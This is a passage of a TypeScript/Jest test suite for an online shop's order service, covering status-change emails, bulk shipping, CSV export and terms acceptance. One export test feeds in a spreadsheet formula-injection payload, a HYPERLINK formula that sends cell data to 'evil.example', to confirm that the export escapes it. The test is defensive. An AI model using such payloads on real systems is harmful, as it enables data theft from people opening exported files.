    // tracking info — otherwise the admin has to retype it afterwards.
    it('persists trackingNumber, shippingCarrier and shippedAt on SHIPPED when provided', async () => {
      const processingOrder = {
        ...mockCreatedOrder,
        status: OrderStatus.PROCESSING,
        guestEmail: 'guest@example.com',
      }
      const shippedOrder = {
        ...processingOrder,
        status: OrderStatus.SHIPPED,
        trackingNumber: 'TRK123456',
        shippingCarrier: 'USPS',
      }
      mockPrismaService.order.findUnique.mockResolvedValue(processingOrder)
      mockPrismaService.order.update.mockResolvedValue(shippedOrder)

      await ordersService.updateStatus('order-1', {
        status: OrderStatus.SHIPPED,
        trackingNumber: 'TRK123456',
        shippingCarrier: 'USPS',
      })

      const callArgs = mockPrismaService.order.update.mock.calls[0]?.[0] as {
        data: {
          trackingNumber?: string
          shippingCarrier?: string | null
          shippedAt?: Date
        }
      }
      expect(callArgs.data.trackingNumber).toBe('TRK123456')
      expect(callArgs.data.shippingCarrier).toBe('USPS')
      expect(callArgs.data.shippedAt).toBeInstanceOf(Date)
    })

    it('does not persist tracking fields when SHIPPED PATCH omits trackingNumber', async () => {
      const processingOrder = {
        ...mockCreatedOrder,
        status: OrderStatus.PROCESSING,
        guestEmail: 'guest@example.com',
      }
      const shippedOrder = { ...processingOrder, status: OrderStatus.SHIPPED }
      mockPrismaService.order.findUnique.mockResolvedValue(processingOrder)
      mockPrismaService.order.update.mockResolvedValue(shippedOrder)

      await ordersService.updateStatus('order-1', { status: OrderStatus.SHIPPED })

      const callArgs = mockPrismaService.order.update.mock.calls[0]?.[0] as {
        data: Record<string, unknown>
      }
      expect('trackingNumber' in callArgs.data).toBe(false)
      expect('shippedAt' in callArgs.data).toBe(false)
    })

    // ── production-started email (#524) ──────────────────────────────────────

    it('sends production-started email on PAID → PROCESSING when the order has MADE_TO_ORDER items', async () => {
      const paidOrder = {
        ...mockCreatedOrder,
        status: OrderStatus.PAID,
        guestEmail: 'guest@example.com',
      }
      const processingOrder = {
        ...paidOrder,
        status: OrderStatus.PROCESSING,
        createdAt: new Date('2026-11-01T00:00:00Z'),
        items: [
          {
            id: 'item-1',
            productSnapshot: { title: 'Moonstone Ring', slug: 'moonstone-ring' },
            quantity: 1,
            product: { stockType: 'MADE_TO_ORDER', productionDays: 7 },
          },
        ],
      }
      mockPrismaService.order.findUnique.mockResolvedValue(paidOrder)
      mockPrismaService.order.update.mockResolvedValue(processingOrder)

      await ordersService.updateStatus('order-1', { status: OrderStatus.PROCESSING })

      expect(mockEmailService.sendProductionStarted).toHaveBeenCalledWith(
        expect.objectContaining({
          recipientEmail: 'guest@example.com',
          orderId: 'order-1',
          items: [{ title: 'Moonstone Ring' }],
          // createdAt 2026-11-01 + 7 days -> Nov 8 2026 (en-US long format)
          expectedShipByText: 'November 8, 2026',
          orderAccessToken: 'signed-order-token',
        }),
      )
    })

    it('does NOT send production-started email when the order has only IN_STOCK items', async () => {
      const paidOrder = {
        ...mockCreatedOrder,
        status: OrderStatus.PAID,
        guestEmail: 'guest@example.com',
      }
      const processingOrder = {
        ...paidOrder,
        status: OrderStatus.PROCESSING,
        createdAt: new Date('2026-11-01T00:00:00Z'),
        items: [
          {
            id: 'item-1',
            productSnapshot: { title: 'Silver Ring', slug: 'silver-ring' },
            quantity: 1,
            product: { stockType: 'IN_STOCK', productionDays: 0 },
          },
        ],
      }
      mockPrismaService.order.findUnique.mockResolvedValue(paidOrder)
      mockPrismaService.order.update.mockResolvedValue(processingOrder)

      await ordersService.updateStatus('order-1', { status: OrderStatus.PROCESSING })

      expect(mockEmailService.sendProductionStarted).not.toHaveBeenCalled()
    })

    it('does NOT send production-started email when guestEmail is absent', async () => {
      const paidOrder = {
        ...mockCreatedOrder,
        status: OrderStatus.PAID,
        guestEmail: null,
      }
      const processingOrder = {
        ...paidOrder,
        status: OrderStatus.PROCESSING,
        createdAt: new Date('2026-11-01T00:00:00Z'),
        items: [
          {
            id: 'item-1',
            productSnapshot: { title: 'Moonstone Ring', slug: 'moonstone-ring' },
            quantity: 1,
            product: { stockType: 'MADE_TO_ORDER', productionDays: 7 },
          },
        ],
      }
      mockPrismaService.order.findUnique.mockResolvedValue(paidOrder)
      mockPrismaService.order.update.mockResolvedValue(processingOrder)

      await ordersService.updateStatus('order-1', { status: OrderStatus.PROCESSING })

      expect(mockEmailService.sendProductionStarted).not.toHaveBeenCalled()
    })

    it('does not roll back PROCESSING transition when production-started email throws', async () => {
      const paidOrder = {
        ...mockCreatedOrder,
        status: OrderStatus.PAID,
        guestEmail: 'guest@example.com',
      }
      const processingOrder = {
        ...paidOrder,
        status: OrderStatus.PROCESSING,
        createdAt: new Date('2026-11-01T00:00:00Z'),
        items: [
          {
            id: 'item-1',
            productSnapshot: { title: 'Moonstone Ring', slug: 'moonstone-ring' },
            quantity: 1,
            product: { stockType: 'MADE_TO_ORDER', productionDays: 5 },
          },
        ],
      }
      mockPrismaService.order.findUnique.mockResolvedValue(paidOrder)
      mockPrismaService.order.update.mockResolvedValue(processingOrder)
      mockEmailService.sendProductionStarted.mockRejectedValueOnce(new Error('Resend down'))

      const result = await ordersService.updateStatus('order-1', {
        status: OrderStatus.PROCESSING,
      })

      expect(result.status).toBe(OrderStatus.PROCESSING)
    })

    it('does not send shipping notification when guestEmail is absent', async () => {
      const processingOrder = {
        ...mockCreatedOrder,
        status: OrderStatus.PROCESSING,
        guestEmail: null,
      }
      const shippedOrder = { ...processingOrder, status: OrderStatus.SHIPPED }
      mockPrismaService.order.findUnique.mockResolvedValue(processingOrder)
      mockPrismaService.order.update.mockResolvedValue(shippedOrder)

      await ordersService.updateStatus('order-1', { status: OrderStatus.SHIPPED })

      expect(mockEmailService.sendShippingNotification).not.toHaveBeenCalled()
    })

    it('sends review-request email when transitioning to DELIVERED with guest email', async () => {
      const shippedOrder = {
        ...mockCreatedOrder,
        status: OrderStatus.SHIPPED,
        guestEmail: 'guest@example.com',
      }
      const deliveredOrder = {
        ...shippedOrder,
        status: OrderStatus.DELIVERED,
        items: [
          {
            id: 'item-1',
            productSnapshot: { slug: 'silver-ring', title: 'Silver Ring' },
            quantity: 1,
          },
        ],
      }
      mockPrismaService.order.findUnique.mockResolvedValue(shippedOrder)
      mockPrismaService.order.update.mockResolvedValue(deliveredOrder)

      await ordersService.updateStatus('order-1', { status: OrderStatus.DELIVERED })

      expect(mockEmailService.sendReviewRequest).toHaveBeenCalledWith(
        expect.objectContaining({
          recipientEmail: 'guest@example.com',
          orderId: 'order-1',
          items: [{ productSlug: 'silver-ring', title: 'Silver Ring' }],
        }),
      )
    })

    it('does not send review-request when guestEmail is absent (registered user)', async () => {
      const shippedOrder = {
        ...mockCreatedOrder,
        status: OrderStatus.SHIPPED,
        guestEmail: null,
      }
      const deliveredOrder = { ...shippedOrder, status: OrderStatus.DELIVERED }
      mockPrismaService.order.findUnique.mockResolvedValue(shippedOrder)
      mockPrismaService.order.update.mockResolvedValue(deliveredOrder)

      await ordersService.updateStatus('order-1', { status: OrderStatus.DELIVERED })

      expect(mockEmailService.sendReviewRequest).not.toHaveBeenCalled()
    })

    it('skips review-request when items have no snapshot slug (deleted products)', async () => {
      const shippedOrder = {
        ...mockCreatedOrder,
        status: OrderStatus.SHIPPED,
        guestEmail: 'guest@example.com',
      }
      const deliveredOrder = {
        ...shippedOrder,
        status: OrderStatus.DELIVERED,
        items: [{ id: 'item-1', productSnapshot: null, quantity: 1 }],
      }
      mockPrismaService.order.findUnique.mockResolvedValue(shippedOrder)
      mockPrismaService.order.update.mockResolvedValue(deliveredOrder)

      await ordersService.updateStatus('order-1', { status: OrderStatus.DELIVERED })

      expect(mockEmailService.sendReviewRequest).not.toHaveBeenCalled()
    })

    it('does not roll back DELIVERED transition when review-request email throws', async () => {
      const shippedOrder = {
        ...mockCreatedOrder,
        status: OrderStatus.SHIPPED,
        guestEmail: 'guest@example.com',
      }
      const deliveredOrder = {
        ...shippedOrder,
        status: OrderStatus.DELIVERED,
        items: [
          {
            id: 'item-1',
            productSnapshot: { slug: 'silver-ring', title: 'Silver Ring' },
            quantity: 1,
          },
        ],
      }
      mockPrismaService.order.findUnique.mockResolvedValue(shippedOrder)
      mockPrismaService.order.update.mockResolvedValue(deliveredOrder)
      mockEmailService.sendReviewRequest.mockRejectedValueOnce(new Error('Resend down'))

      const result = await ordersService.updateStatus('order-1', {
        status: OrderStatus.DELIVERED,
      })

      expect(result.status).toBe(OrderStatus.DELIVERED)
      expect(mockLoyaltyService.awardForDelivered).toHaveBeenCalled()
    })
  })

  // ── bulkMarkShipped ───────────────────────────────────────────────────────

  describe('bulkMarkShipped()', () => {
    it('ships every order in the batch when all are PROCESSING', async () => {
      const processingOrderOne = {
        ...mockCreatedOrder,
        id: 'order-1',
        status: OrderStatus.PROCESSING,
      }
      const processingOrderTwo = {
        ...mockCreatedOrder,
        id: 'order-2',
        status: OrderStatus.PROCESSING,
      }
      mockPrismaService.order.findUnique
        .mockResolvedValueOnce(processingOrderOne)
        .mockResolvedValueOnce(processingOrderTwo)
      mockPrismaService.order.update
        .mockResolvedValueOnce({ ...processingOrderOne, status: OrderStatus.SHIPPED })
        .mockResolvedValueOnce({ ...processingOrderTwo, status: OrderStatus.SHIPPED })

      const result = await ordersService.bulkMarkShipped({
        shippingCarrier: 'USPS',
        items: [
          { orderId: 'order-1', trackingNumber: '9400111899223197428490' },
          { orderId: 'order-2', trackingNumber: '9400111899223197428506' },
        ],
      })

      expect(result.shippedCount).toBe(2)
      expect(result.results).toEqual([
        { orderId: 'order-1', success: true },
        { orderId: 'order-2', success: true },
      ])
    })

    it('ships the valid orders and reports the rest when one order has an invalid transition', async () => {
      const processingOrder = { ...mockCreatedOrder, id: 'order-1', status: OrderStatus.PROCESSING }
      const pendingOrder = { ...mockCreatedOrder, id: 'order-2', status: OrderStatus.PENDING }
      mockPrismaService.order.findUnique
        .mockResolvedValueOnce(processingOrder)
        .mockResolvedValueOnce(pendingOrder)
      mockPrismaService.order.update.mockResolvedValueOnce({
        ...processingOrder,
        status: OrderStatus.SHIPPED,
      })

      const result = await ordersService.bulkMarkShipped({
        shippingCarrier: 'USPS',
        items: [
          { orderId: 'order-1', trackingNumber: '9400111899223197428490' },
          { orderId: 'order-2', trackingNumber: '9400111899223197428506' },
        ],
      })

      expect(result.shippedCount).toBe(1)
      expect(result.results[0]).toEqual({ orderId: 'order-1', success: true })
      const secondResult = result.results[1]
      expect(secondResult).toBeDefined()
      expect(secondResult?.orderId).toBe('order-2')
      expect(secondResult?.success).toBe(false)
      expect(secondResult?.error).toContain('Cannot transition')
    })
  })

  // ── exportToCsv ───────────────────────────────────────────────────────────

  describe('exportToCsv()', () => {
    function buildOrderForExport(overrides: Record<string, unknown> = {}): Record<string, unknown> {
      return {
        id: 'order-1',
        userId: null,
        guestEmail: 'guest@example.com',
        status: OrderStatus.PAID,
        subtotal: new Decimal('99.98'),
        shippingCost: new Decimal('5.00'),
        total: new Decimal('104.98'),
        shippingAddress: {
          fullName: 'Jane Doe',
          addressLine1: '123 Main St',
          city: 'New York',
          state: 'NY',
          postalCode: '10001',
          country: 'US',
        },
        trackingNumber: '9400111899223481750000',
        createdAt: new Date('2026-05-19T12:30:00Z'),
        items: [
          { productSnapshot: { title: 'Silver Ring' }, quantity: 2 },
          { productSnapshot: { title: 'Crystal Bracelet' }, quantity: 1 },
        ],
        ...overrides,
      }
    }

    it('exports a formula-looking customer name as literal text (#764)', async () => {
      mockPrismaService.order.findMany.mockResolvedValueOnce([
        buildOrderForExport({
          shippingAddress: {
            fullName: '=HYPERLINK("https://evil.example/?"&A2,"Open")',
            addressLine1: '@SUM(A1:A9)',
            city: 'New York',
            postalCode: '10001',
            country: 'US',
          },
        }),
      ])

      const csv = await ordersService.exportToCsv({})
      const orderRow = csv.split('\r\n')[1] ?? ''

      expect(orderRow).toContain('"\'=HYPERLINK(""https://evil.example/?""&A2,""Open"")"')
      expect(orderRow).not.toMatch(/,=HYPERLINK|,"=HYPERLINK/)
      expect(orderRow).toContain(',104.98,')
    })

    it('returns just the header row when no orders match the filters', async () => {
      mockPrismaService.order.findMany.mockResolvedValueOnce([])

      const csv = await ordersService.exportToCsv({})

      expect(csv).toBe(
        'order_id,date,customer_email,customer_name,shipping_address,items,subtotal,shipping,total,status,tracking_number',
      )
    })

    it('renders monetary fields in USD (not cents) with 2-decimal precision', async () => {
      mockPrismaService.order.findMany.mockResolvedValueOnce([buildOrderForExport()])

      const csv = await ordersService.exportToCsv({})

      // Spreadsheet apps need plain "99.98", not "9998" cents or "99.9800000".
      expect(csv).toContain(',99.98,5.00,104.98,')
    })

    it('renders createdAt as an ISO 8601 string', async () => {
      mockPrismaService.order.findMany.mockResolvedValueOnce([buildOrderForExport()])

      const csv = await ordersService.exportToCsv({})

      expect(csv).toContain('2026-05-19T12:30:00.000Z')
    })

    it('joins line items in a single cell as "Title × qty | Title × qty"', async () => {
      mockPrismaService.order.findMany.mockResolvedValueOnce([buildOrderForExport()])

      const csv = await ordersService.exportToCsv({})

      // The cell contains a `|` (no comma, no quote), so it doesn't need quoting.
      expect(csv).toContain('Silver Ring × 2 | Crystal Bracelet × 1')
    })

    it('forwards status + date filters to Prisma', async () => {
      mockPrismaService.order.findMany.mockResolvedValueOnce([])

      await ordersService.exportToCsv({
        status: OrderStatus.PAID,
        from: '2026-05-01',
        to: '2026-05-31',
      })

      expect(mockPrismaService.order.findMany).toHaveBeenCalledWith(
        expect.objectContaining({
          where: {
            status: OrderStatus.PAID,
            createdAt: {
              gte: new Date('2026-05-01'),
              lte: new Date('2026-05-31'),
            },
          },
          orderBy: { createdAt: 'desc' },
        }),
      )
    })

    it('escapes commas in the shipping address so CSV stays valid', async () => {
      // Comma in the rendered address ("123 Main St, New York NY 10001, US") must
      // not split the row into extra columns when opened in Excel.
      mockPrismaService.order.findMany.mockResolvedValueOnce([buildOrderForExport()])

      const csv = await ordersService.exportToCsv({})

      expect(csv).toContain('"123 Main St, New York NY 10001, US"')
    })

    it('falls back to userId in the email column when guestEmail is null', async () => {
      mockPrismaService.order.findMany.mockResolvedValueOnce([
        buildOrderForExport({ guestEmail: null, userId: 'user-42' }),
      ])

      const csv = await ordersService.exportToCsv({})

      // user-42 should appear in the email column (third field).
      expect(csv.split('\r\n')[1]?.split(',')[2]).toBe('user-42')
    })
  })

  describe('acceptTerms()', () => {
    const currentDto = {
      termsVersion: 'v1-2026-09',
      privacyVersion: 'v1-2026-09',
      refundPolicyVersion: 'v2-2026-11',
    }
    const context = { ipAddress: '203.0.113.9', userAgent: 'jest/1' }

    it('records terms acceptance for the order owner', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce({
        id: 'order-1',
        userId: 'user-1',
        terms: null,
      })
      mockPrismaService.orderTerms.create.mockResolvedValueOnce({ id: 'terms-1' })
      const authedUser = { id: 'user-1', role: Role.USER } as User

      await ordersService.acceptTerms('order-1', currentDto, authedUser, null, context)

      expect(mockPrismaService.orderTerms.create).toHaveBeenCalledWith({
        data: expect.objectContaining({
          orderId: 'order-1',
          termsVersion: currentDto.termsVersion,
          ipAddress: '203.0.113.9',
          userAgent: 'jest/1',
        }),
      })
    })

    it('accepts a guest with a valid order-access token', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce({
        id: 'order-1',
        userId: null,
        terms: null,
      })
      mockPrismaService.orderTerms.create.mockResolvedValueOnce({ id: 'terms-1' })
      mockJwtService.verify.mockReturnValueOnce({ purpose: 'order-access', orderId: 'order-1' })

      await ordersService.acceptTerms('order-1', currentDto, null, 'signed', context)

      expect(mockPrismaService.orderTerms.create).toHaveBeenCalled()
    })

    it('returns the existing row when terms were already accepted (idempotent)', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce({
        id: 'order-1',
        userId: 'user-1',
        terms: { id: 'terms-existing' },
      })
      mockPrismaService.orderTerms.findUniqueOrThrow.mockResolvedValueOnce({ id: 'terms-existing' })
      const authedUser = { id: 'user-1', role: Role.USER } as User

      const result = await ordersService.acceptTerms(
        'order-1',
        currentDto,
        authedUser,
        null,
        context,
      )

      expect(result).toEqual({ id: 'terms-existing' })
      expect(mockPrismaService.orderTerms.create).not.toHaveBeenCalled()
    })

    it('rejects stale legal versions with BadRequestException', async () => {
      const staleDto = { ...currentDto, termsVersion: 'v0-2020-01' }
      const authedUser = { id: 'user-1', role: Role.USER } as User

      await expect(
        ordersService.acceptTerms('order-1', staleDto, authedUser, null, context),
      ).rejects.toThrow(BadRequestException)
    })

    it('throws NotFoundException when the order does not exist', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce(null)
      const authedUser = { id: 'user-1', role: Role.USER } as User

      await expect(
        ordersService.acceptTerms('missing', currentDto, authedUser, null, context),
      ).rejects.toThrow(NotFoundException)
    })

    it('throws ForbiddenException when a non-owner, non-admin caller has no matching token', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce({
        id: 'order-1',
        userId: 'user-owner',
        terms: null,
      })
      const otherUser = { id: 'user-other', role: Role.USER } as User

      await expect(
        ordersService.acceptTerms('order-1', currentDto, otherUser, null, context),
      ).rejects.toThrow(ForbiddenException)
    })

    it('throws UnauthorizedException when no auth is presented for a guest order', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce({
        id: 'order-1',
        userId: null,
        terms: null,
      })

      await expect(
        ordersService.acceptTerms('order-1', currentDto, null, null, context),
      ).rejects.toThrow(UnauthorizedException)
    })

    it('throws UnauthorizedException on a valid-format token whose orderId does not match', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce({
        id: 'order-1',
        userId: null,
        terms: null,
      })
      mockJwtService.verify.mockReturnValueOnce({
        purpose: 'order-access',
        orderId: 'different-order',
      })

      await expect(
        ordersService.acceptTerms('order-1', currentDto, null, 'signed', context),
      ).rejects.toThrow(UnauthorizedException)
    })
  })
})
